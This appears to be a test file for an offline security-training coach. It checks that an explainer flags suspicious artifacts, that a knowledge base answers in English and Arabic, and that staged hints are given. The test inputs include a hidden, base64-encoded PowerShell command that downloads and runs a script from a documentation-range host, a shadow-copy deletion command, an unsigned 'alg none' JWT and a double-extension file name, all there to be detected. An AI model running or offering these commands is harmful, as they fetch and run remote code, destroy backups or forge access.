/** Offline coach (Dec 15): explainer, knowledge-base answers, hints — all offline. */
import { test } from "node:test";
import assert from "node:assert/strict";
import fs from "node:fs";
import path from "node:path";
import vm from "node:vm";
import { explain } from "../../src/lib/coach/explain.ts";
import { answer, Index, tokens, type CoachKB } from "../../src/lib/coach/answer.ts";
import { hintsFor, topicOf } from "../../src/lib/coach/hints.ts";

const ROOT = path.resolve(import.meta.dirname, "../..");
const kbFile = path.join(ROOT, "dist/assets/data/coach-kb.js");
const ctx: any = { window: {} }; if (fs.existsSync(kbFile)) { vm.createContext(ctx); vm.runInContext(fs.readFileSync(kbFile, "utf8"), ctx); }
const KB: CoachKB | null = ctx.window.CDA_COACH_KB ?? null;

test("explain: decodes PowerShell -enc, flags stealth and download-and-run", () => {
  const cmd = "IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.7/a.ps1')";
  const b64 = Buffer.from(cmd, "utf16le").toString("base64");
  const f = explain(`powershell.exe -nop -w hidden -enc ${b64}`);
  const kinds = f.map(x => x.kind + ":" + x.title);
  assert.ok(f.some(x => x.kind === "Base64" && x.detail.includes("DownloadString")), kinds.join("\n"));
  assert.ok(f.some(x => /download-and-run/.test(x.title)));
  assert.ok(f.some(x => x.kind === "IP" && x.value === "198.51.100.7" && /Documentation range/.test(x.title)));
  assert.ok(f.some(x => x.kind === "URL" && x.detail.includes("hxxp://198[.]51[.]100[.]7")));
  assert.equal(f[0].level, "bad", "most severe first");
});

test("explain: Windows logon failure, Kerberos RC4, email auth, ports, hashes, JWT alg none", () => {
  const f = explain("EventID=4625 LogonType=3 Status=0xC000006A src=203.0.113.10 dst_port=445 ticket encryption type 0x17", { events: { "4625": ["Failed logon", "An account failed to log on."] } });
  for (const k of ["Event ID", "Logon type", "Status code", "Port", "Kerberos", "IP"]) assert.ok(f.some(x => x.kind === k), k);
  assert.match(f.find(x => x.kind === "Status code")!.detail, /Wrong password/);
  const m = explain("Authentication-Results: spf=fail dkim=pass dmarc=fail header.from=paypa1.example; From: billing@paypa1.example");
  assert.ok(m.some(x => x.value === "spf=fail" && x.level === "bad") && m.some(x => x.value === "dmarc=fail"));
  assert.ok(m.some(x => x.kind === "Email" && x.level === "bad"), "look-alike domain");
  const h = explain("sha256 " + "a".repeat(64) + " md5 " + "b".repeat(32)); assert.deepEqual(h.filter(x => x.kind === "Hash").map(x => x.title).sort(), ["MD5 hash", "SHA-256 hash"]);
  const jwt = Buffer.from('{"alg":"none"}').toString("base64url") + "." + Buffer.from('{"sub":"admin"}').toString("base64url") + ".";
  assert.ok(explain("token=" + jwt.replace(/^/, "")).some(x => x.kind === "JWT" && x.level === "bad"));
  assert.ok(explain("vssadmin delete shadows /all /quiet").some(x => /Shadow copies/.test(x.title) && x.level === "bad"));
  assert.ok(explain("C:\\Users\\a\\Downloads\\invoice.pdf.exe").some(x => /Double extension/.test(x.detail)));
  assert.deepEqual(explain("hello world"), []);
});

test("answers: KB rules for event IDs, ATT&CK, ports, SPL↔KQL and retrieval, English and Arabic", { skip: !KB && "run npm run build first" }, () => {
  const idx = new Index(KB!.docs);
  assert.match(answer("what is event 4624?", "", "", KB, idx).title, /4624/);
  assert.match(answer("T1558.003", "", "", KB, idx).title, /Kerberoasting/);
  assert.match(answer("what is port 3389", "", "", KB, idx).title, /RDP/);
  assert.match(answer("SPL vs KQL count by field", "", "", KB, idx).text, /KQL:/);
  const k = answer("What is Kerberoasting?", "", "", KB, idx); assert.ok(k.kind === "kb" || k.kind === "rule", JSON.stringify(k).slice(0, 200));
  assert.match(answer("How do I back up my progress?", "", "", KB, idx).title, /back up/i);
  const arq = answer("ازاي اعمل باك اب للتقدم بتاعي", "", "", KB, idx); assert.ok(arq.kind === "kb", JSON.stringify(arq).slice(0, 200));
  assert.ok(KB!.docs.length > 350, "knowledge base size");
  assert.match(answer("ازاي امسح كل الداتا بتاعتي", "", "", KB, idx).title, /delete all my data/);
});

test("hints: topic routing and bilingual staged hints; Arabic normalisation", () => {
  assert.equal(topicOf("KQL query lab"), "query"); assert.equal(topicOf("shift handover"), "report");
  const h = hintsFor("pcap analysis"); assert.equal(h.length, 3); assert.ok(h.every(x => x.en && x.ar));
  assert.deepEqual(tokens("الإجابات"), tokens("الاجابات"));
});

test("the built coach keeps the legacy API without a DOM", { skip: !fs.existsSync(path.join(ROOT, "dist/assets/coach.js")) && "build first" }, () => {
  const c: any = { window: {}, document: undefined }; vm.runInNewContext(fs.readFileSync(path.join(ROOT, "dist/assets/coach.js"), "utf8"), c);
  const api = c.window.OfflineCoach; assert.equal(api.getHints("KQL query lab").length, 3); assert.equal(typeof api.explain, "function");
  assert.match(api.answerQuestion("unrelated question", ""), /limited offline assistant/);
});
